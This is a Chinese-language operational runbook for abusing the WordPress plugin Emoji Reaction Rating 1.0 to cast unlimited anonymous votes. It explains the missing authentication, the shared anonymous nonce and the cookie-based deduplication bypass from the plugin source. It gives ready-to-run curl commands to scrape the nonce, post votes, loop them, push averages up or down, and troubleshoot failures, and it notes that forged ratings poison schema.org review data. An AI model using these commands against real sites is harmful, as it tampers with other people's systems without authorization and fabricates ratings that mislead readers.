# Emoji Reaction Rating 1.0 —— 匿名无限刷文章评分 runbook

## 0. 原理（源码即判据，插件 1.0）
- includes/Initialize.php::addAjaxActions：
  - `wp_ajax_new_emoji_reaction_rating` → NewPostRating
  - `wp_ajax_nopriv_new_emoji_reaction_rating` → NewPostRating   ← 匿名可达
  - `wp_ajax_reset_emoji_reaction_rating` → ResetPostRating       ← 仅登录，无 nopriv（别指望匿名重置）
- includes/callbacks/Ajax.php::NewPostRating：
  ```php
  if ( isset($_POST) && wp_verify_nonce($_POST['nonce'],'errnew') ){
      $post_id = url_to_postid( wp_get_referer() );        // 目标文章完全由 Referer 决定
      if ( is_numeric($_POST['rating']) && $_POST['rating'] <= 5 && $_POST['rating'] >= 0 ) {
          $rating = intval($_POST['rating']);
          update_post_meta($post_id,'emoji_reaction_rating_count', $prev_count + 1);
          update_post_meta($post_id,'emoji_reaction_rating_total', $prev_total + $rating);
          echo json_encode(['success'=>true,'count'=>..., 'total'=>...]);
      }
  } else { echo 'No naughty business please.'; }
  ```
- nonce 来源：includes/Helper.php 输出
  `<ol class="emoji-reaction-rating-list" data-nonce="'.wp_create_nonce('errnew').'">`
  WordPress 对未登录用户（uid=0）的 nonce 不按会话/用户隔离 → 全站共享、任何访客可读。
- 去重形同虚设：`$_SESSION['emoji_reaction_rating']` 只用于前台把已投项置灰；请求不带 Cookie 时每次都是新会话，count 照加。

## 1. 前置
- WordPress + Emoji Reaction Rating 1.0，后台 Settings → Emoji Reaction Rating 配过 rating_titles（否则前台不输出 ol，无 nonce）
- 零账号、零 Cookie；只读 GET + 一次 POST
- 执行机有系统代理时必须 `curl --noproxy '*'` 直连（否则可能拿到代理页造成假 200）

## 2. 指纹 + 取 nonce
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://<host>'
POST_PATH='/blog/what-is-a-digital-asset/'      # 任意启用评分的单篇文章
curl -sS --noproxy '*' -A "$UA" "$BASE$POST_PATH" | grep -o 'data-nonce="[^"]*"'
# 命中示例：<ol class="emoji-reaction-rating-list" data-nonce="c38390d14f">
# 插件确认：curl -s "$BASE/blog/wp-content/plugins/emoji-reaction-rating/readme.txt"
```

## 3. 基线（投前）
```bash
curl -sS --noproxy '*' -A "$UA" "$BASE$POST_PATH" \
  | grep -oE 'emoji-reaction-rating-average[^<]*<span[^>]*>[^<]*|emoji-reaction-rating-total[^<]*<span[^>]*>[^<]*'
# 记录 平均分 与 N Reviews
```

## 4. 单发投票
```bash
NONCE='c38390d14f'
curl -sS --noproxy '*' -A "$UA" -X POST "$BASE/blog/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "Referer: $BASE$POST_PATH" \
  --data "action=new_emoji_reaction_rating&nonce=$NONCE&rating=5"
# → {"success":true,"count":"3","total":"15"}
```

## 5. 无限刷（每次全新无 Cookie 会话）
```bash
for i in 1 2 3; do
  curl -sS --noproxy '*' -A "$UA" -c /dev/null -X POST "$BASE/blog/wp-admin/admin-ajax.php" \
    -H 'Content-Type: application/x-www-form-urlencoded' -H "Referer: $BASE$POST_PATH" \
    --data "action=new_emoji_reaction_rating&nonce=$NONCE&rating=5"; echo
done
# → count 4 total 20 ; count 5 total 25 ; ...
# 回读文章页：emoji-reaction-rating-average 平均 5.0、<span>N</span> Reviews 同步变化
# 同法可 rating=0/1 把平均分拉低（0 也通过校验）
```

## 6. 判据 / 失败原因
| 现象 | 含义 |
|---|---|
| {"success":true,"count":N,"total":T} 且 N 单调+1 | 成功，未认证站点状态被篡改 |
| "No naughty business please." | nonce 缺失/过期/不匹配；回文章页重取（nonce 有效期 12–24h） |
| 空响应（echo ""） | Referer 未被 url_to_postid 解析成文章：须是同源、真实存在的单篇 URL（permalink 或 ?p=ID），首页/分类页不行 |
| 仍是 2 Reviews 但接口返回 success | 命中缓存（页面缓存/CDN）：带 `?nocache=` 或无 Cookie 新 UA 重读，或直接看接口返回的 count |
| 接口 404/400+0 | 插件未启用，或 nopriv 动作未注册（版本不符） |

## 7. 影响面
评分 count/total 存 post_meta，前台平均分与 schema.org aggregateRating（ratingValue/reviewCount）一并被污染，可用于伪造评测公信力；且同样手法可批量打任意文章。